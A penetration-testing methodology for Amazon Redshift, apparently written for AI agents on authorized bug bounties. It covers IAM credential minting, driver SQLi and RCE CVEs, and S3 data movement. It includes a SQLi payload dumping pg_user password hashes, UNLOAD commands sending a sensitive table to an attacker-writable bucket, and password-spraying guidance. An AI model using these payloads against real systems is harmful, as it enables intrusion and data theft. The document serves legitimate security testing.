---
technology: "Amazon Redshift"
kind: bug-bounty-methodology
audience: ai-agent
status: upstream-only
family: databases
version: "1.1"
last-refresh: "2026-12-02"
source: "upstream-only; zero corpus evidence by design (owner-approved new-unit wave 2026-11-13) — CVE-2024-12744/12745/12746 affected+fixed versions verified against AWS security bulletin AWS-2024-015 (2024-12-24); 2026 driver RCE class (CVE-2026-119084 JDBC <2.3.0 per AWS-2026-168; CVE-2026-8178 JDBC <2.2.2 per AWS-2026-028, GHSA/GitLab CWE-470; CVE-2026-8838 redshift_connector eval()-in-vector_in per AWS-2026-033) verified at 2026-12-02; 2025 defaults verified against the AWS Security Blog 'Amazon Redshift enhances security by changing default behavior in 2025' and the Management Guide behavior-changes page; IAM credential flow per AWS docs (GetClusterCredentials / redshift-serverless GetCredentials, IAM:/IAMA: prefixes, AutoCreate→CreateClusterUser, DbGroups, 900–3600s; COPY/UNLOAD IAM_ROLE DEFAULT + ASSUMEROLE + role chaining; enhanced VPC routing) + rewritten from HackTricks (src/network-services-pentesting/5439-pentesting-redshift.md), CC BY-NC 4.0, accessed 2026-11-13"
provenance: "hybrid: corpus-grounded (1 ledger rows, internal coverage ledger) + HackTricks enrichment 2026-11-13; enriched to the FastAPI methodology standard 2026-12-02 (added triage table, deepened phases with command→expected-output and decision points, driver-RCE 2026 class, VULNERABLE/SECURE pairs, noise/scope discipline, verified CVE quick table, coverage closeout, References). Correction recorded: Python UDFs reached END OF SUPPORT 2026-07-01 (v1.0 said 'existing ones keep working'); creation was blocked after 2025-10-30. TLS-1.2-minimum enforcement date restated as 2026-01-31 per current AWS English docs. Primary sources in References; credit in source line"
---

# Amazon Redshift bug-bounty methodology

Companion overview: [[redshift]]. Cloud-side enumeration and privilege analysis: [[aws]]. Wire-level SQL method shared with the Postgres family: [[postgres]].

**Audience & rules of engagement.** Red teamers and bug-bounty hunters operating under written authorization, within the program's scope and rate limits. Everything here is single-request, low-volume, and evidence-oriented. State-changing SQL (COPY/UNLOAD, CREATE USER, GRANT), IAM credential minting, and anything that writes to or reads from S3 is gated behind explicit permission — minting a database session from a captured IAM role *is* using the customer's account, so treat it as an authorized action, not recon. Do not brute-force at volume, do not port-scan the internal VPC off the back of an SSRF, and do not exfiltrate more rows than a proof needs.

## Where the money is (triage priority)

The Redshift attack surface is two perimeters welded together — a Postgres wire protocol and an AWS IAM door — so the payouts cluster differently from a plain database. Work this table top-down on a fresh target.

| Priority | Class | Typical Redshift shape | Typical severity |
|---|---|---|---|
| 1 | IAM credential mint → DB session | A captured principal can call `redshift:GetClusterCredentials` / `redshift-serverless:GetCredentials` and log in with no DB password; `CreateClusterUser`/`JoinGroup` widen it | High–Critical |
| 2 | Driver-side RCE (2026 class) | App/BI tool builds a JDBC URL from untrusted input (JDBC < 2.3.0 / < 2.2.2) → class-loading RCE; or a client on redshift_connector < 2.1.14 talks to a malicious/MITM endpoint → `eval()` RCE | Critical |
| 3 | Legacy public cluster | `PubliclyAccessible=true` + `0.0.0.0/0` on 5439 + default parameter group → internet-facing Postgres surface for spray/SQLi | High–Critical |
| 4 | Driver-side metadata SQLi | App forwards user input into a metadata API (`getTables`/`get_tables`/`SQLColumns`) on a vulnerable driver → SQL runs as the app's DB user | High |
| 5 | Post-auth data movement | Master user (provisioned) UNLOADs query results to attacker-writable S3 / COPYs from attacker S3; `IAM_ROLE DEFAULT` + over-broad role = pivot | High |
| 6 | Lambda UDF pivot | A `CREATE EXTERNAL FUNCTION` Lambda running an over-privileged or VPC-attached role is a jump into the AWS account / private network | High |
| 7 | Credential/username enumeration | Auth error text distinguishes bad password from unknown user; master user often `awsuser` | Low–Medium (amplifier) |
| 8 | Transport / posture on legacy estates | `require_ssl` off, plaintext downgrade, TLS terminated upstream of a plaintext internal hop | Low–Medium |

Phases 0–2 build the target map and the IAM pivot; Phase 3 is the client/driver bug classes (the freshest payouts); Phase 4 is post-auth movement; Phase 5 frames the report against the 2025 baseline.

## Phase 0 — Endpoint and network posture

**Precondition:** an in-scope endpoint or an AWS account you can enumerate from (see [[aws]]). Goal: establish reachability, the public-exposure signature, and which security era the resource belongs to — everything downstream branches on legacy-vs-2025-default.

- Port **5439/TCP**; endpoint patterns: provisioned `<clusterid>.<random>.<region>.redshift.amazonaws.com` (`.amazonaws.com.cn` in China), serverless `<workgroup>.<random>.<region>.redshift-serverless.amazonaws.com`. Default port + default SG made these Shodan/Censys-visible for years.
- Check `PubliclyAccessible` and the security group: `0.0.0.0/0` on 5439 is the legacy-exposure signature. Since **January 2025**, new clusters/workgroups and snapshot restores default to public access **disabled**, encryption on, secure connections enforced via the new `default.redshift-2.0` parameter group (`require_ssl=true`) — legacy resources predate this and are the population worth your time.
- **Enhanced VPC routing**: without it, COPY/UNLOAD traffic egresses via the internet path (including to other AWS services); with it, traffic stays in the VPC. The setting routes packets — it grants no bucket permissions by itself.
- Serverless (Jun 2025 change): workgroup endpoints are created in up to three AZs — enumerate all workgroup VPCE DNS names to find the reachable one.

```bash
# Reachability — is 5439 open, and does it speak the Postgres startup handshake?
nc -vz -w5 cluster.example.redshift.amazonaws.com 5439
# -> succeeded  => reachable (legacy public, or you are inside the VPC/peered)
# -> timeout    => not publicly reachable; pivot to the IAM path (Phase 2C) or an in-VPC foothold

# Cloud-side posture, if you hold any read on the account (preferred — no packets to the DB)
aws redshift describe-clusters \
  --query 'Clusters[].{id:ClusterIdentifier,pub:PubliclyAccessible,enc:Encrypted,evpc:EnhancedVpcRouting,pg:ClusterParameterGroups[0].ParameterGroupName}'
aws redshift-serverless list-workgroups \
  --query 'workgroups[].{wg:workgroupName,pub:publiclyAccessible}'
```

**Decision point.** `PubliclyAccessible=true` + a `0.0.0.0/0` ingress on 5439 → legacy estate; the whole network/SQLi surface is live, and the *delta to the 2025 defaults* is itself the finding (Phase 5). `PubliclyAccessible=false` → the realistic entry points are credentials, IAM abuse, SSRF-into-VPC-path, and the driver bugs (Phase 3); do not keep knocking on 5439.

**Evidence to capture:** the resolved endpoint, `nc` result, and the `describe-clusters`/`list-workgroups` JSON showing `PubliclyAccessible`/`Encrypted`/parameter-group — a one-line posture record you will cite in the report's "exposure" paragraph.

## Phase 1 — Connect and enumerate (Postgres tooling)

**Precondition:** reachability (Phase 0) plus any one credential (DB password, or a minted IAM session from Phase 2C). Goal: confirm it is Redshift (not vanilla Postgres), read the role/privilege map, and bank a baseline.

```bash
psql "host=cluster.example.redshift.amazonaws.com port=5439 user=awsuser dbname=dev sslmode=require"
```

TLS 1.2+ with PFS ciphers is required by the service; modern parameter groups set `require_ssl=true` (the `default.redshift-2.0` family), so plaintext downgrade is closed, and as of the **2026-01-31** minimum-TLS change, TLS 1.0/1.1 clients are rejected outright. If `sslmode=require` fails but `sslmode=disable` succeeds, that is a legacy `require_ssl=false` parameter group — note it (Phase 5). In-session recon:

```sql
select version();          -- Redshift stamps "Redshift" into the version banner — confirms you are not on vanilla Postgres
\l                         -- databases
\du                        -- roles
select * from pg_user;     -- usernames + (hashed) passwd column visibility depends on your privilege
select * from svv_redshift_sessions;
select current_user, current_setting('require_ssl');
```

Expected: the `version()` banner contains `Redshift` and a build number — that is your fingerprint and your CVE-matching anchor for Phase 5. Record it verbatim.

Error oracle: authentication failures differentiate wrong password from nonexistent user — exploit for username enumeration during approved, low-volume spraying; the master user is often `awsuser`. **Decision point:** if the error text is identical for both cases, enumeration is dead on this path — pivot to cloud-side user discovery (`pg_user` once you are in, or IAM identities that map to DB users) rather than forcing it.

**Evidence to capture:** the `version()` string, the `\du`/`pg_user` output (redacted to the fact that you could read it), and the exact auth-error strings if you are claiming an enumeration oracle.

## Phase 2 — Authentication paths (test all three)

Goal: get a session. Redshift exposes three independent auth channels; a program that locks down one often leaves another live. Replay one known-valid identity across all three before concluding anything.

**A. Database passwords** — master user and created users; candidate sets from the environment's service accounts. Low-volume spraying only; the error oracle above rates each attempt.

**B. IAM-driven drivers** — JDBC/ODBC `authMech=IAM` with provider plug-ins (`plugin_name=com.amazon.redshift.plugin.OktaCredentialsProvider` and SAML/Azure AD/Identity Center siblings). SSO plug-ins spin up a **local webserver for the loopback callback** — a captured callback leaks the SAML assertion or temp credentials; position to observe loopback traffic on operator workstations. Note the 2025 transport bug in this path: **CVE-2025-5279** — the Python connector's Azure OAuth2 plugin skipped TLS certificate validation against the IdP, so a MITM on the workstation→IdP hop could harvest the assertion; gate it on the connector version.

**C. Cloud-side mint — the pivot from [[aws]]:** a compromised IAM principal that can call the Redshift credential action gets a database session without ever knowing a DB password.

Provisioned clusters:

```bash
aws redshift get-cluster-credentials --cluster-identifier CLUSTER_ID \
    --db-user pentest --db-name dev --duration-seconds 900
# -> {"DbUser": "IAM:pentest", "DbPassword": "<TEMP_PW>", "Expiration": "..."}
psql "host=cluster.example.redshift.amazonaws.com user='IAM:pentest' password='<TEMP_PW>' dbname=dev sslmode=require"
```

Serverless workgroups use a different API and resource shape:

```bash
aws redshift-serverless get-credentials --workgroup-name WG --db-name dev --duration-seconds 900
# returns dbUser / dbPassword; the IAM policy must allow the dbname resource for the named database
```

Mechanics that change the blast radius:

- The returned DB user is prefixed **`IAM:`** when `AutoCreate=false` and **`IAMA:`** when `AutoCreate=true`. `AutoCreate=true` requires `redshift:CreateClusterUser` on the policy and will *create the DB user on the fly with password disabled* — i.e. a principal with that permission bootstraps its own database identity.
- `--db-groups` adds the session to existing DB groups on login (membership = whatever those groups were granted); without it the session has only `PUBLIC`. The group names must be allowed by the `dbgroup` resource ARNs in the policy.
- Credential lifetime defaults to **900s**, max **3600s**.

```bash
# Enumerate the exact Redshift-credential reach of a captured role before you mint (no DB packets yet)
aws iam simulate-principal-policy --policy-source-arn <ROLE_ARN> \
  --action-names redshift:GetClusterCredentials redshift:GetClusterCredentialsWithIAM \
  redshift:CreateClusterUser redshift:JoinGroup redshift-serverless:GetCredentials
```

**Decision point.** Does the role have `GetClusterCredentials` (or `redshift-serverless:GetCredentials`)? Do `CreateClusterUser`/`JoinGroup` widen the resulting access (auto-provisioned users, group-granted rights)? This is a **different action space from RDS** — `rds-db:connect` does nothing here; don't burn the check. If only `GetClusterCredentials` is present and no groups are specifiable, the minted session is a bare `IAM:`/`PUBLIC` user — still a foothold for Phase 3/4 reads, but shape the report to its real privilege, not the master user's.

**Evidence to capture:** the `simulate-principal-policy` result (proves the permission without using it), then — if authorized to mint — the minted username (`IAM:`/`IAMA:` prefix), a single `select current_user` confirming the session, and which groups it landed in.

## Phase 3 — Driver-side client vulnerabilities (the app/BI surface)

The drivers are a surface of their own: any application, BI tool, ETL job, or notebook that embeds the Redshift JDBC/ODBC driver or `redshift_connector` can be attacked without ever authenticating to the warehouse directly. Two distinct classes, and the 2026 class (RCE) outranks the 2024 class (SQLi).

### 3.1 Driver-side metadata SQLi (CVE-2024-12744 / -12745 / -12746)

The drivers built metadata queries with **unquoted** user input. Any application that passes attacker-controlled catalog/schema/pattern arguments into a metadata API executes injected SQL under the app's DB user.

| Driver | Affected | Vulnerable APIs | Fixed |
| --- | --- | --- | --- |
| JDBC | 2.1.0.31 | `getSchemas` / `getTables` / `getColumns` | 2.1.0.32 (or revert 2.1.0.30) |
| Python connector | 2.1.4 | `get_schemas` / `get_tables` / `get_columns` | 2.1.5 (or revert 2.1.3) |
| ODBC | 2.1.5.0 | `SQLTables` / `SQLColumns` | 2.1.6.0 (or revert 2.1.4.0) |

(Published 2024-12-24, AWS bulletin AWS-2024-015; NVD rates CVE-2024-12744 CVSS 8.) Python connector shape:

```python
import redshift_connector
conn = redshift_connector.connect(host='cluster.example.redshift.amazonaws.com',
                                  database='dev', user='lowpriv', password='<PASSWORD>')
cur = conn.cursor()
# table_name_pattern is concatenated unquoted in 2.1.4:
cur.get_tables(table_schema='public',
               table_name_pattern="%' UNION SELECT usename, passwd FROM pg_user--")
```

```python
# VULNERABLE (application code) — user input reaches a metadata API verbatim on a vulnerable driver
@app.get("/catalog")
def catalog(table_filter: str):
    return cur.get_tables(table_name_pattern=table_filter)   # attacker controls the pattern

# SECURE — patched driver AND the app never forwards raw user input into catalog APIs
#   pip install 'redshift_connector>=2.1.5'   (JDBC >=2.1.0.32, ODBC >=2.1.6.0)
ALLOWED = {"invoices", "users", "orders"}
@app.get("/catalog")
def catalog(table_filter: str):
    if table_filter not in ALLOWED:
        raise HTTPException(422, "unknown table")
    return cur.get_tables(table_name_pattern=table_filter)
```

Impact framing: runs as the connector's database user — a low-priv app account escalates its read scope, not server RCE. **Evidence:** the metadata call, the injected clause, and the returned rows that prove SQL executed (e.g. `pg_user` usernames appearing where table names should be).

### 3.2 Driver-side RCE — the 2026 class

Current-year and the highest-severity driver bugs. Two trigger shapes:

**Connection-parameter class loading (JDBC).** The driver could load and execute arbitrary classes while processing **JDBC connection URL parameters or AWS credentials-profile fields**. Any component that builds a JDBC URL or credentials profile from untrusted input — a BI tool letting users define a data source, an app accepting a connection string, a config pulled from a user-writable store — becomes an RCE sink in the application's context.

| CVE | Driver | Affected | Trigger | Fixed |
| --- | --- | --- | --- | --- |
| CVE-2026-8178 (CVSS 8.1, CWE-470) | JDBC (`redshift-jdbc42`) | < 2.2.2 | unsafe reflection via connection URL parameters | 2.2.2 (AWS-2026-028) |
| CVE-2026-119084 | JDBC | < 2.3.0 | class loading via connection URL params **and** credentials-profile fields | 2.3.0 (AWS-2026-168, 2026-11-03) |

```text
# VULNERABLE — untrusted value concatenated into the JDBC URL on a pre-2.3.0 driver
jdbc:redshift://<endpoint>:5439/dev?<attacker-controlled key>=<value that selects a class>

# SECURE — pin the driver and never let untrusted input define connection URL params or the credentials profile
#   JDBC >= 2.3.0  (covers both CVE-2026-8178 and CVE-2026-119084)
#   build the URL from a fixed template; allowlist any user-supplied field (db name, host from an approved set)
```

**`eval()` on server data (Python connector) — CVE-2026-8838.** `redshift_connector` before **2.1.14** called Python's `eval()` inside `vector_in()` on values returned by the server, so a **malicious or MITM'd endpoint** achieves code execution on the *client* when a query returns a vector column. This flips the trust direction: the client is the victim, the server is the attacker. It makes any "connect your warehouse" integration, or any client that can be pointed at an attacker endpoint, an RCE target. Fixed 2.1.14 (AWS-2026-033); affected-version ranges differ across trackers, so verify the exact installed version. If you cannot upgrade, the interim mitigation is to avoid queries that return vector columns.

**Decision point.** The deployed driver version — not the server — is the whole finding here. Audit the *actual* artifact (the jar/wheel in the container or lockfile), because `requirements.txt` can look clean while a stale wheel ships. If you can influence a JDBC URL on a pre-2.3.0 client, that is an RCE PoC; if you can stand up an endpoint a pre-2.1.14 Python client will connect to, that is an RCE PoC. Demonstrate with a benign marker (a DNS/HTTP callback, a file write to a scratch path), never a destructive payload.

**Evidence:** the driver version string, the controlled input path (where the URL/endpoint comes from), and a benign proof of execution (callback hit or marker file) — not a full shell.

## Phase 4 — Post-auth data movement (provisioned master user)

**Precondition:** a session (Phase 2) with enough privilege — the provisioned master user is the data-movement engine; a bare `IAM:`/`PUBLIC` session or serverless (no superuser) is not, so check `current_user` first and shape expectations.

- **Exfil**: `UNLOAD` of query results to S3 the role can write; `COPY` **from** attacker-controlled/reader S3 for staging. Both run under an IAM role attached to the warehouse, not your DB user — the DB session is the trigger, the IAM role is the authority.

```sql
-- The role reference decides the blast radius:
UNLOAD ('select * from sensitive')
  TO 's3://attacker-writable-bucket/dump_'
  IAM_ROLE 'arn:aws:iam::ACCOUNT:role/RedshiftCopyRole';   -- a named role you must be allowed to use
UNLOAD ('select * from sensitive') TO 's3://...' IAM_ROLE DEFAULT;  -- the cluster's default role, if one is set
```

- `IAM_ROLE DEFAULT` uses whatever role is set default on the cluster — enumerate it, then read *that role's* S3 and service reach; AWS scopes the default role to resources carrying the `redshift` service tag / catalog-name convention, but a broadly-scoped default role is a real pivot. The **`ASSUMEROLE`** privilege gates which users/groups may use COPY/UNLOAD roles at all (`GRANT ASSUMEROLE ...`); a session that holds it, or a cluster with it granted to `PUBLIC`, widens who can move data. **Role chaining** (comma-separated ARNs in `IAM_ROLE`) assumes each role in turn — the mechanism for cross-account UNLOAD, and a path to a bucket in an account the warehouse's base role could not reach alone.
- **External schemas (Spectrum)** — extend the readable surface to the data lake under the Spectrum IAM role.
- **UDFs**: creation of new **Python** UDFs was blocked after **2025-10-30**, and Python UDFs reached **end of support on 2026-07-01** — as of now they no longer execute, so a Python-UDF technique is dead on a current cluster (correction to earlier guidance that said existing ones keep working). They never had network/filesystem access regardless — database compute, never host RCE. **Lambda** UDFs (`CREATE EXTERNAL FUNCTION`) are the live pivot: they run in the function's IAM role and VPC, so an over-privileged or VPC-connected Lambda is a jump into AWS / the private network / internal endpoints — but not into the Redshift host filesystem.
- Parameter-group checks that change your stealth calculus: `require_ssl`, `enable_user_activity_logging` (off = quieter), `max_concurrency_scaling_clusters`.
- Serverless: same TCP/SQL surface, **no superuser** — shape the report accordingly.

**Scope gate:** `UNLOAD`/`COPY` write and read real data across a real account boundary — run them only with explicit permission, to a bucket you control that is in scope, with the smallest query that proves the reach (e.g. `select 1`, or a single-row canary), and clean up the objects afterward.

**Evidence:** the exact `UNLOAD`/`COPY` statement, the role ARN used, and the single object written (its key and size) — enough to prove data can cross the boundary without dumping the warehouse.

## Phase 5 — Report against the 2025 baseline

New estates: public-off + enforced TLS + encryption at rest mean sniffing/MITM of the wire is out; entry is credentials, IAM, SSRF-into-VPC-path, or driver bugs (Phase 3). Legacy estates: everything Phase 0 said, plus the *delta to the current defaults* as the finding — "this cluster predates the January 2025 secure defaults: public, unencrypted, `require_ssl=false`" is a concrete, defensible report even before a single row is read.

Severity rules of thumb: IAM-mint or driver RCE to a session/host — Critical; cross-tenant/cross-account data movement — High; legacy public exposure with weak auth — High; metadata SQLi under a low-priv app user — High (read-scope escalation); username enumeration / transport hardening gaps — Low–Medium amplifiers. Map to the program rubric and name the AWS resource precisely (cluster id / workgroup, region, account).

## Noise and scope discipline — what NOT to do at volume

- **No credential floods.** Low-volume spraying only, and only where authorized; the auth-error oracle lets you rate a handful of attempts without a flood. Lockout and detection on `awsuser` burn the engagement.
- **Mint is an action, not recon.** `GetClusterCredentials`/`GetCredentials` creates a usable DB session (and, with `AutoCreate`, a DB *user*) in the customer's account. Enumerate the *permission* with `simulate-principal-policy` first; mint only under explicit scope.
- **Do not port-scan the VPC off an SSRF/Lambda pivot.** Prove reachability to one in-scope internal target, not a sweep.
- **UNLOAD/COPY touch real S3.** Single-canary proofs to an in-scope attacker-controlled bucket; delete afterward; never UNLOAD a full sensitive table "to confirm."
- **Driver RCE proofs stay benign.** A DNS/HTTP callback or a scratch-file write demonstrates execution; do not drop a shell or persist.
- **Audit the deployed artifact, not the repo.** Container images and lockfiles pin stale driver wheels long after the manifest looks patched — read the jar/wheel actually loaded.

## Verified CVE quick table (current-year weighted)

| Component | CVE | Problem (attacker view) | Fixed |
|---|---|---|---|
| JDBC driver | CVE-2026-119084 | Class loading via JDBC connection-URL params **and** credentials-profile fields → code execution in the app context; influence the URL/profile and you have RCE | 2.3.0 (AWS-2026-168) |
| JDBC driver | CVE-2026-8178 (CVSS 8.1, CWE-470) | Unsafe reflection: arbitrary class loading via connection-URL params → RCE | 2.2.2 (AWS-2026-028) |
| redshift_connector (Python) | CVE-2026-8838 | `eval()` on server-returned vector data in `vector_in()` → a malicious/MITM endpoint executes code on the *client* | 2.1.14 (AWS-2026-033) |
| redshift_connector (Python) | CVE-2025-5279 | Azure OAuth2 plugin skips IdP TLS cert validation → MITM harvests the assertion/credentials on the workstation→IdP hop | upgrade per advisory |
| JDBC driver | CVE-2024-12744 (CVSS 8) | Metadata-API SQLi (`getSchemas`/`getTables`/`getColumns`) → SQL runs as the app's DB user | 2.1.0.32 |
| Python connector | CVE-2024-12745 | Metadata-API SQLi (`get_schemas`/`get_tables`/`get_columns`) | 2.1.5 |
| ODBC driver | CVE-2024-12746 | Metadata-API SQLi (`SQLTables`/`SQLColumns`) | 2.1.6.0 |

The 2026 RCE rows are the live technique: any Redshift client component is a target independent of the warehouse's own posture. Match the *deployed* driver version, and treat a sub-2.3.0 JDBC client whose connection string you can influence, or a sub-2.1.14 Python client you can point at your endpoint, as an RCE candidate before testing anything server-side. The 2024 SQLi rows still matter wherever an app forwards user input into a catalog API on an un-upgraded driver.

## Coverage closeout — falsifiable claims

Frame coverage as claims you tried to *disprove*. A claim you attacked and could not break is evidence; a ticked checklist is not. For each, record the method, the result, and the boundary you did not cross.

| Claim you tried to prove | Rejected (secure) if |
|---|---|
| The endpoint is reachable and publicly exposed | 5439 is not publicly reachable and `PubliclyAccessible=false` on every in-scope resource (Phase 0) |
| A captured IAM principal can mint a DB session | no in-scope role holds `GetClusterCredentials`/`GetCredentials`; `simulate-principal-policy` denies it (Phase 2C) |
| Minting escalates beyond a bare session | `CreateClusterUser`/`JoinGroup`/specifiable `--db-groups` are absent, so the session is `IAM:`/`PUBLIC` only (Phase 2C) |
| A deployed driver is RCE-vulnerable | JDBC ≥ 2.3.0 and `redshift_connector` ≥ 2.1.14 on every client whose connection URL/endpoint you can influence (Phase 3.2) |
| An app forwards user input into a vulnerable metadata API | drivers are patched (≥ 2.1.0.32 / 2.1.5 / 2.1.6.0) or the app allowlists catalog arguments (Phase 3.1) |
| A session can move data across a boundary | the session lacks UNLOAD/COPY authority (bare `IAM:`/serverless/no `ASSUMEROLE`), or every usable role is tightly scoped (Phase 4) |
| The wire or transport is observable in cleartext | `require_ssl=true`, TLS 1.2+ enforced end to end, no plaintext internal hop you can observe (Phase 0/1/5) |

The claim rarely closable from outside: plaintext on an internal segment when TLS terminates upstream of the warehouse. Name it as a deployment requirement on the customer, not a property you disproved.

## Appendix — tools in prose

psql (primary client), the AWS CLI (`redshift get-cluster-credentials` / `redshift-serverless get-credentials` and peer actions, `iam simulate-principal-policy` to check reach without using it — see [[aws]]), redshift_connector / JDBC / ODBC drivers (both the vulnerable and fixed versions above — pin JDBC ≥ 2.3.0 and `redshift_connector` ≥ 2.1.14 on your own test clients), Shodan/Censys for legacy-endpoint discovery, and a lockfile/image auditor (`pip-audit` / `osv-scanner` / jar inspection) to match the *deployed* driver against the CVE table rather than the manifest.

## References

- AWS security bulletin AWS-2024-015, Redshift JDBC/Python/ODBC metadata-API SQLi (CVE-2024-12744/-12745/-12746) — https://aws.amazon.com/security/security-bulletins/AWS-2024-015
- NVD, CVE-2024-12744 — https://nvd.nist.gov/vuln/detail/CVE-2024-12744
- GitHub Advisory GHSA-8596-2jgr-ppj7, Redshift JDBC SQLi (CVE-2024-12744) — https://github.com/advisories/GHSA-8596-2jgr-ppj7
- AWS security bulletin 2026-168-AWS, Redshift JDBC class-loading RCE (CVE-2026-119084, < 2.3.0) — https://aws.amazon.com/security/security-bulletins/2026-168-aws/
- GitLab Advisory Database, Redshift JDBC unsafe reflection (CVE-2026-8178, < 2.2.2, CWE-470) — https://advisories.gitlab.com/maven/com.amazon.redshift/redshift-jdbc42/CVE-2026-8178/
- AWS security bulletin 2026-033-AWS, redshift_connector `eval()` in `vector_in()` (CVE-2026-8838, fixed 2.1.14) — https://aws.amazon.com/security/security-bulletins/2026-033-aws
- NVD, CVE-2026-8838 — https://nvd.nist.gov/vuln/detail/CVE-2026-8838
- Amazon Redshift vulnerability listing (CVE-2025-5279 Azure OAuth2 plugin TLS skip; aggregate) — https://cvemon.intruder.io/cves/products/amazon-redshift-vulnerabilities
- AWS Security Blog, "Amazon Redshift enhances security by changing default behavior in 2025" — https://aws.amazon.com/blogs/security/amazon-redshift-enhances-security-by-changing-default-behavior-in-2025
- AWS Management Guide, Behavior changes in Amazon Redshift (2025 defaults, TLS 1.2 minimum, Python UDF end of support) — https://docs.aws.amazon.com/redshift/latest/mgmt/behavior-changes.html
- AWS, GetClusterCredentials API reference (IAM:/IAMA: prefixes, AutoCreate, DbGroups, 900–3600s) — https://docs.aws.amazon.com/redshift/latest/APIReference/API_GetClusterCredentials.html
- AWS, Generating IAM credentials via CLI/API — https://docs.aws.amazon.com/redshift/latest/mgmt/generating-iam-credentials-cli-api.html
- AWS, redshift-serverless GetCredentials API reference — https://docs.aws.amazon.com/redshift-serverless/latest/APIReference/API_GetCredentials.html
- AWS, COPY/UNLOAD authorization parameters (IAM_ROLE, DEFAULT, role chaining) — https://docs.aws.amazon.com/redshift/latest/dg/copy-parameters-authorization.html
- AWS, Creating an IAM role as default for Amazon Redshift — https://docs.aws.amazon.com/redshift/latest/mgmt/default-iam-role.html
- AWS, Chaining IAM roles in Amazon Redshift — https://docs.aws.amazon.com/redshift/latest/mgmt/authorizing-redshift-service-chaining-roles.html
- AWS Big Data Blog, Python UDFs reach end of support after June 30, 2026 — https://aws.amazon.com/blogs/big-data/amazon-redshift-python-user-defined-functions-will-reach-end-of-support-after-june-30-2026
- HackTricks, 5439 pentesting Redshift (CC BY-NC 4.0; rewritten) — https://book.hacktricks.xyz/network-services-pentesting/5439-pentesting-redshift
